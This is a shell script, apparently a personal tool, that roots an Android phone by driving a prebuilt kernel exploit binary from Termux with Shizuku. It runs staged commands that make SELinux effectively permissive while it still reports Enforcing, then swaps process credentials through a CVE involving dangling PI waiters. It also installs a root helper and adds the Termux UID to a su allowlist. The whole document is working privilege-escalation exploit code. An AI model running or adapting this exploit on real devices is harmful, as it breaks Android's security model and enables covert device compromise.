#!/system/bin/sh
# rootme.sh - one command temporary root on the phone (RAM-only).
# Run from Termux with Shizuku running:  root
# or: rish -c 'sh /data/local/tmp/rootme.sh'
# One attempt per boot: an in-boot retry can corrupt kernel state and reboot.
B=/data/local/tmp/y75_full
L=/data/local/tmp
chmod 755 "$B" 2>/dev/null
[ -x "$B" ] || { echo "missing $B (push ghostlock_y75_full first)"; exit 1; }

BOOT=$(cat /proc/sys/kernel/random/boot_id 2>/dev/null)
PREV=$(cat $L/rootme_bootid 2>/dev/null)

helper_live() {
  [ -n "$BOOT" ] || return 1
  [ -S "$L/rootd.sock" ] || return 1
  grep -qx "boot_id=$BOOT" "$L/root_ok" 2>/dev/null || return 1
  out=$("$B" su -c 'printf ROOTD_PROBE' 2>/dev/null)
  [ "$out" = "ROOTD_PROBE" ]
}

if [ -n "$BOOT" ] && [ "$PREV" = "$BOOT" ]; then
  if helper_live; then
    echo "root helper already running this boot - use: root"
  else
    echo "already tried this boot - reboot the phone before trying root again"
  fi
  exit 4
fi
# New boot: only clear shell-owned logs; root-owned leftovers (rootd.sock,
# root_ok) cannot be removed by shell uid 2000 in sticky /data/local/tmp.
# The helper unlinks the stale socket as root and rewrites root_ok with the
# current boot_id, so old files are harmless.
rm -f $L/perm_node.log $L/perm_high.log $L/rt/ROOT_OK 2>/dev/null
[ -n "$BOOT" ] && echo "$BOOT" > $L/rootme_bootid 2>/dev/null

# su client: symlink to the ELF binary. A file literally named "su" under
# /data/local/tmp cannot be executed on this phone (EPERM), so it is "rootsu".
# Usage: rootsu [-h] [-c CMD]  (-h = shell domain via runcon for binder calls)
rm -f $L/su 2>/dev/null
ln -sf "$B" "$L/rootsu" 2>/dev/null || echo "warning: could not create $L/rootsu" >&2

# Allow the Termux app itself (direct `su`, no Shizuku round-trip) through the
# helper's peer-UID allowlist. uid 0 and 2000 are always allowed by the helper.
TERMUX_UID=$(stat -c %u /data/data/com.termux 2>/dev/null)
# Before stage 1 the shell domain is enforcing and cannot stat the 0700 app
# dir; pm works there and reports "package:com.termux uid:10228".
[ -n "$TERMUX_UID" ] || TERMUX_UID=$(pm list packages -U 2>/dev/null | awk '$1=="package:com.termux" {sub("uid:","",$2); print $2}')
case "$TERMUX_UID" in
  ''|*[!0-9]*) echo "warning: cannot determine Termux uid; su from Termux may be denied" >&2 ;;
  *)
    grep -qx "$TERMUX_UID" $L/allowed_uids 2>/dev/null ||
      echo "$TERMUX_UID" >> $L/allowed_uids
    ;;
esac

# The permissive_map keeps enforce=1 (getenforce still says Enforcing), so
# verify the actual effect on a protected file instead.
perm_live() {
  head -c1 /proc/sched_debug > /dev/null 2>&1 && return 0
  grep -Eq 'permmap: open /sys/fs/pstore = [0-9]' $L/perm_high.log 2>/dev/null && return 0
  return 1
}

stage1() {
  rm -f $L/perm_node.log
  Y75_PERM_TARGETED=1 Y75_PERM=node "$B" permmap > $L/perm_node.log 2>&1 &
  i=0
  while [ $i -lt 60 ]; do
    sleep 5; i=$((i+1))
    grep -q 'holding the fake node page' $L/perm_node.log 2>/dev/null && break
  done
  NODE=$(grep -o 'node=[0-9a-f]*' $L/perm_node.log 2>/dev/null | tail -1 | cut -d= -f2)
  [ -n "$NODE" ] || return 2
  echo "node=$NODE"
  rm -f $L/perm_high.log
  Y75_PERM_TARGETED=1 Y75_PERM=high Y75_NODE=$NODE "$B" permmap > $L/perm_high.log 2>&1 &
  i=0
  while [ $i -lt 60 ]; do
    sleep 5; i=$((i+1))
    grep -q 'holding the fake node page' $L/perm_high.log 2>/dev/null && break
  done
  perm_live
}

if perm_live; then
  echo "stage 1: already permissive"
else
  echo "stage 1: permissive (one attempt)"
  if ! stage1 || ! perm_live; then
    echo "stage 1 failed - reboot the phone before trying root again"
    exit 3
  fi
  echo "stage 1 OK: permissive"
fi

echo "stage 2: root (one attempt)"
echo "if the phone reboots: start Shizuku, then run root again"
# Linger: on success the exploit process parks forever (keeps the CVE's
# dangling PI waiter stacks valid until reboot), so it runs in the background
# and this script only waits for the helper.
Y75_GRAFT_INIT=1 Y75_LINGER=1 Y75_KEEP_ENFORCING=1 "$B" credswap &
CPID=$!
i=0
while [ $i -lt 120 ]; do
  sleep 5; i=$((i+1))
  if helper_live; then
    echo "root OK: helper is up"
    exit 0
  fi
  kill -0 "$CPID" 2>/dev/null || break
done
echo "attempt missed - reboot the phone before trying root again"
exit 5
